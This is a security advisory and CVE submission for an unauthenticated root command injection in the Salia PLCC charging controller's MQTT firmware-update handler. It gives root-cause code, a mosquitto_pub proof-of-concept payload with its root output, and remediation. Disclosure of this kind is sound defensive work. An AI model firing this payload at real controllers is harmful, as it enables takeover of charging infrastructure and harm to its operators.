# [CVE-TBD] eCharge Hardy Barth Salia PLCC 2.3.12 OS Command Injection

## VulDB Submission Fields

- Vendor: eCharge Hardy Barth
- Product: Salia PLCC
- Version or Commit: 2.3.12
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/echarge-salia-plcc/01-mqtt-updatefirmwareurl-command-injection
- Description:

```
An OS command injection vulnerability was discovered in eCharge Hardy Barth Salia PLCC firmware v2.3.12. The MQTT control daemon /srv/salia/mqtt.php passes the payload of topic port0/salia/updatefirmwareurl unquoted into a shell command executed with shell_exec() in the firmware-update handler. The firmware ships a Mosquitto broker configured with allow_anonymous true on TCP 1883 and on WebSocket 9001, and the WebSocket listener is reachable without authentication through the lighttpd /mqtt proxy, so an unauthenticated network attacker can publish a crafted payload. Reproduction: mosquitto_pub -h <host> -p 1883 -t port0/salia/updatefirmwareurl -m 'http://127.0.0.1/x; id > /srv/salia/pwn.txt; :' and then read /srv/salia/pwn.txt, which contains uid=0(root). Because mqtt.php is started as root from /etc/rc.local, the attacker obtains root command execution and can install a forged firmware image or alter the device configuration. Proposed CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (9.8).
```

---

## Technical Disclosure

### Summary

The Salia PLCC charging controller runs an MQTT-based control plane. The MQTT broker is configured for anonymous access, and the control daemon subscribes to `port0/salia/#`. The handler for `port0/salia/updatefirmwareurl` concatenates the message payload directly into a `wget` command line without quoting or validation. A single unauthenticated MQTT publish therefore executes arbitrary shell commands as root.

### Affected Product and Firmware

- Vendor: eCharge Hardy Barth GmbH
- Product: Salia PLCC (I2SE Tarragon platform)
- Firmware: 2.3.12, build `2.3_pre12_20241218` (2024-12-18)
- Web stack: lighttpd 1.4.67, PHP 8.1.29, Mosquitto 2.0.18, `php-cgi` control daemon `/srv/salia/mqtt.php`

### Vulnerability Details and Root Cause

`/srv/salia/mqtt.php` handles the firmware-update URL topic as follows:

```php
if ($topic=="port0/salia/updatefirmwareurl" || $topic=="port0/salia/fwup") {
    shell_exec('rm -Rf /srv/usb-rauc/* >/dev/null 2>/dev/null');
    $this->charge_class->Stop_Charging_and_Write_Chargelog();
    shell_exec('(wget --no-check-certificate '.$msg.' -q -O /srv/usb-rauc/firmware.raucb && rauc install /srv/usb-rauc/firmware.raucb && echo "reboot :: updatefirmwareurl" >>/var/log/update.log && executor rbt) &');
    return;
}
```

`$msg` is the raw MQTT payload. It is placed in an unquoted shell word, so `;`, `$( )`, backticks and `|` are interpreted by `/bin/sh`. The same pattern exists in the related `port0/salia/updatefirmware` handler and in the `changeconfig` firmware-URL field.

The daemon is started as root by `/etc/rc.local`:

```
/srv/salia/start.sh &
  -> php-cgi /srv/salia/mqtt.php &
```

### Vulnerable Component / Function / Call Chain

```
MQTT publish (anonymous, TCP 1883 / WS 9001 / HTTP /mqtt)
  -> Mosquitto broker (allow_anonymous true)
  -> mqtt.php main loop -> mqtt_salia($topic, $msg)
  -> topic "port0/salia/updatefirmwareurl"
  -> shell_exec('(wget --no-check-certificate '.$msg.' ... ) &')
  -> /bin/sh -c ... (root)
```

Reachable from the web port as well: lighttpd proxies `^/mqtt` to `127.0.0.1:9001` and `/mqtt` is not listed in the `auth.require` rules:

```
$HTTP["url"] =~ "^/mqtt" {
    proxy.server = ( "" => ( ( "host" => "127.0.0.1", "port" => "9001" ) ) )
    proxy.header = ( "upgrade" => "enable" )
}
```

The unauthenticated `/api.php` endpoint also publishes to this topic (`port0/salia/updatefirmwareurl` is in `$mqtt_write_topics`), providing an additional HTTP-only path.

### Authentication Requirements and Attack Conditions

- No credentials are required. The broker has `allow_anonymous true` and the HTTP `/mqtt` proxy has no auth rule.
- The attacker must be able to reach TCP 1883/9001, or HTTP(S) port 80/443 and speak MQTT over WebSocket.
- No user interaction, no prior state and no firmware signature bypass are required.

### Proof of Concept and Reproduction

1. Publish the payload without credentials:

```bash
mosquitto_pub -h <host> -p 1883 \
  -t 'port0/salia/updatefirmwareurl' \
  -m 'http://127.0.0.1/x; id > /srv/salia/pwn.txt; :'
```

2. Read the command output:

```bash
cat /srv/salia/pwn.txt
uid=0(root) gid=0(root) groups=0(root)
```

The `:` terminator keeps the remaining `wget -q -O ... && rauc install ...` part syntactically valid; that part fails harmlessly because the fake URL returns 404.

### Observed Results and Evidence

In an isolated rehost of the extracted 2.3.12 rootfs with the firmware's own Mosquitto and `mqtt.php`:

```
$ mosquitto_pub -h 127.0.0.1 -p 1883 -t 'port0/salia/updatefirmwareurl' \
    -m 'http://127.0.0.1/x; id > /srv/salia/pwn2.txt; :'
Client null received CONNACK (0)
...
$ cat /srv/salia/pwn2.txt
uid=0(root) gid=0(root) groups=0(root)
```

Daemon output:

```
Connecting to 127.0.0.1 (127.0.0.1:80)
wget: server returned error: HTTP/1.1 404 Not Found
No such file: /srv/usb-rauc/firmware.raucb
```

An unauthenticated WebSocket upgrade to `http://<host>/mqtt` also returned `101 Switching Protocols` and an MQTT `CONNACK`, confirming that the broker is reachable through the web port without authentication.

### Security Impact

- Arbitrary command execution as root on the charging controller.
- Full device compromise: firmware installation from an attacker-controlled URL, configuration modification, credential changes (`/etc/htpasswd/.htpasswd`) and disabling of charging.
- The device is a commercial charging-park controller; compromise can affect charging availability and the OCPP backend connection.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS 3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` (9.8)

### Related CVEs / Novelty Analysis

- CVE-2025-5873 covers unrestricted upload in `/firmware.php`; CVE-2025-10371 covers unrestricted upload via `/api.php` `setrfidlist`. Both are file-write issues.
- CVE-2025-48417 covers a hard-coded TLS key for the web interface.
- CVE-2025-3881/3882/3883 are command injections in the different cPH2 product (`check_req.php`, `nwcheckexec.php`, `index.php`).
- No public CVE covers `mqtt.php` or the `updatefirmwareurl` handler; this is a distinct component, sink and CWE class.

### Suggested Remediation

- Require authentication and authorization on the MQTT broker; remove `allow_anonymous true` and restrict the `/mqtt` proxy.
- Never interpolate MQTT payloads into shell commands. Use `escapeshellarg()` and validate the URL with `filter_var(..., FILTER_VALIDATE_URL)`, or perform the download in a non-shell HTTP client.
- Run `mqtt.php` with the least privilege required instead of root.

### Disclosure Status

- Reported to the vendor: yes.
- CVE status: CVE-TBD.
- Public exploit: no, this directory is the initial disclosure material.
